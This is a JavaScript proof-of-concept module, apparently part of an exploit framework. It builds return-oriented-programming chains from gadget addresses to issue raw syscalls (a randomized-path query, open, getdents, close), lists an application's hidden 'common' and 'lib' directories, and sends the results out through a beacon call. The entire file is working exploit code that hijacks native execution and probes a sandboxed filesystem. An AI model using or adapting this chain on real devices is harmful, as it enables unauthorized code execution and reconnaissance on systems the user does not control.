// probe203 — path build at the actual randomized-name NUL (len-1), then list
// <app>/common and try <app>/common/lib.
//
//   round 0: randomized_path(0, pbuf, &len)
//   round 1: pbuf[len-1] += "/common"; open(O_DIRECTORY); getdents; close
//   round 2: pbuf[len-1] += "/common/lib"; open(O_DIRECTORY); getdents; close
//   round 3: pbuf[len-1] += "/common_ex/lib"; open(O_DIRECTORY); getdents; close
const p203_SYS_OPEN = 5;
const p203_SYS_CLOSE = 6;
const p203_SYS_GETDENTS = 0x110;
const p203_SYS_RANDOMIZED_PATH = 0x25a;
const p203_O_RDONLY = 0;
const p203_O_DIRECTORY = 0x20000;

globalThis.POC_ROUNDS = 4;
globalThis.POC_QUIET = false;

let p203_pbuf = 0;
let p203_lenptr = 0;
let p203_dbuf1 = 0;
let p203_dbuf2 = 0;
let p203_dbuf3 = 0;
let p203_fd = 0;
let p203_count1 = 0;
let p203_count2 = 0;
let p203_count3 = 0;

function p203_u32(addr) {
  return stage_view.getUint32(addr - native_context.stage.backing, true);
}

function p203_u64(addr) {
  const off = addr - native_context.stage.backing;
  return BigInt(stage_view.getUint32(off, true)) | (BigInt(stage_view.getUint32(off + 4, true)) << 32n);
}

function p203_qword(text, index) {
  let v = 0n;
  for (let j = 0; j < 8; j++) {
    const c = index + j < text.length ? text.charCodeAt(index + j) : 0;
    v |= BigInt(c) << BigInt(8 * j);
  }
  return v;
}

function p203_write_string_raw(T, addr, text) {
  const words = [];
  for (let i = 0; i < text.length; i += 8) {
    words.push(T.pop_rax, p203_qword(text, i), T.pop_rdi, addr + i, T.store_rax);
  }
  return { raw: words, tag: 'path' };
}

function p203_call(T, rax, args) {
  const regs = [T.pop_rdi, T.pop_rsi, T.pop_rdx, T.pop_rcx, T.pop_r8, T.pop_r9];
  const raw = [T.pop_rax, rax];
  for (let i = 0; i < args.length; i++) raw.push(regs[i], args[i]);
  raw.push(T.syscall_wrapper);
  return raw;
}

function p203_fd_call(T, rax, rest) {
  const raw = [T.pop_rdi, p203_fd, T.mov_rax_ptr_rdi, T.mov_rdi_rax, T.pop_rax, rax];
  for (const word of rest) raw.push(word);
  raw.push(T.syscall_wrapper);
  return raw;
}

function p203_open(T, flags, tag) {
  const raw = p203_call(T, p203_SYS_OPEN, [p203_pbuf, flags]);
  raw.push(T.pop_rdi, p203_fd, T.store_rax);
  return { raw, tag };
}

function poc_prepare() {
  p203_pbuf = malloc(0x100);
  p203_lenptr = malloc(4);
  p203_dbuf1 = malloc(0x1000);
  p203_dbuf2 = malloc(0x1000);
  p203_dbuf3 = malloc(0x1000);
  p203_fd = malloc(8);
  p203_count1 = malloc(8);
  p203_count2 = malloc(8);
  p203_count3 = malloc(8);
  for (let i = 0; i < 0x100; i++) write8(p203_pbuf + i, 0);
  write64(p203_lenptr, 0x100);
  for (let i = 0; i < 0x1000; i++) {
    write8(p203_dbuf1 + i, 0);
    write8(p203_dbuf2 + i, 0);
    write8(p203_dbuf3 + i, 0);
  }
  write64(p203_fd, 0);
  write64(p203_count1, 0);
  write64(p203_count2, 0);
  write64(p203_count3, 0);

  globalThis.PROBE_OUTPUTS = [];
}

function poc_run() {
  const T = native_context.targets;
  const round = globalThis.POC_ROUND;

  if (round === 0) {
    return [
      { rax: p203_SYS_RANDOMIZED_PATH, address: T.syscall_wrapper, args: [0, p203_pbuf, p203_lenptr], tag: 'randomized_path' },
    ];
  }

  const len = p203_u32(p203_lenptr);
  const nul = len > 0 ? len - 1 : 10;
  let suffix;
  let dbuf;
  let count;
  if (round === 1) {
    suffix = '/common';
    dbuf = p203_dbuf1;
    count = p203_count1;
  } else if (round === 2) {
    suffix = '/common/lib';
    dbuf = p203_dbuf2;
    count = p203_count2;
  } else {
    suffix = '/common_ex/lib';
    dbuf = p203_dbuf3;
    count = p203_count3;
  }

  return [
    p203_write_string_raw(T, p203_pbuf + nul, suffix),
    p203_open(T, p203_O_RDONLY | p203_O_DIRECTORY, 'open_dir'),
    { raw: p203_fd_call(T, p203_SYS_GETDENTS, [T.pop_rsi, dbuf, T.pop_rdx, 0x1000]), tag: 'getdents' },
    { raw: [T.pop_rdi, count, T.store_rax], tag: 'save_count' },
    { raw: p203_fd_call(T, p203_SYS_CLOSE, []), tag: 'close_dir' },
  ];
}

function p203_parse(dbuf, count) {
  const base = native_context.stage.backing;
  let off = 0;
  let out = '';
  let guard = 0;
  while (off + 8 <= count && guard < 64) {
    const reclen = stage_view.getUint16(dbuf - base + off + 4, true);
    const dtype = stage_view.getUint8(dbuf - base + off + 6);
    const namlen = stage_view.getUint8(dbuf - base + off + 7);
    let name = '';
    for (let i = 0; i < namlen && i < 64; i++) {
      const c = stage_view.getUint8(dbuf - base + off + 8 + i);
      name += c >= 32 && c < 127 ? String.fromCharCode(c) : '?';
    }
    out += name + ':' + dtype + ',';
    if (reclen <= 0) break;
    off += reclen;
    guard++;
  }
  return out;
}

function poc_done() {
  return globalThis.POC_ROUND + 1 >= 4;
}

function poc_finish() {
  const base = native_context.stage.backing;
  let path = '';
  for (let i = 0; i < 0x30; i++) {
    const c = stage_view.getUint8(p203_pbuf - base + i);
    path += c >= 32 && c < 127 ? String.fromCharCode(c) : '.';
  }
  const c1 = p203_u32(p203_count1);
  const c2 = p203_u32(p203_count2);
  const c3 = p203_u32(p203_count3);
  beacon(
    'P203',
    `path=${path}|len=${p203_u32(p203_lenptr)}|open_ret=0x${p203_u64(p203_fd).toString(16)}|c1=${c1}|common=${p203_parse(p203_dbuf1, c1)}|c2=${c2}|lib=${p203_parse(p203_dbuf2, c2)}|c3=${c3}|lib2=${p203_parse(p203_dbuf3, c3)}`,
  );
}
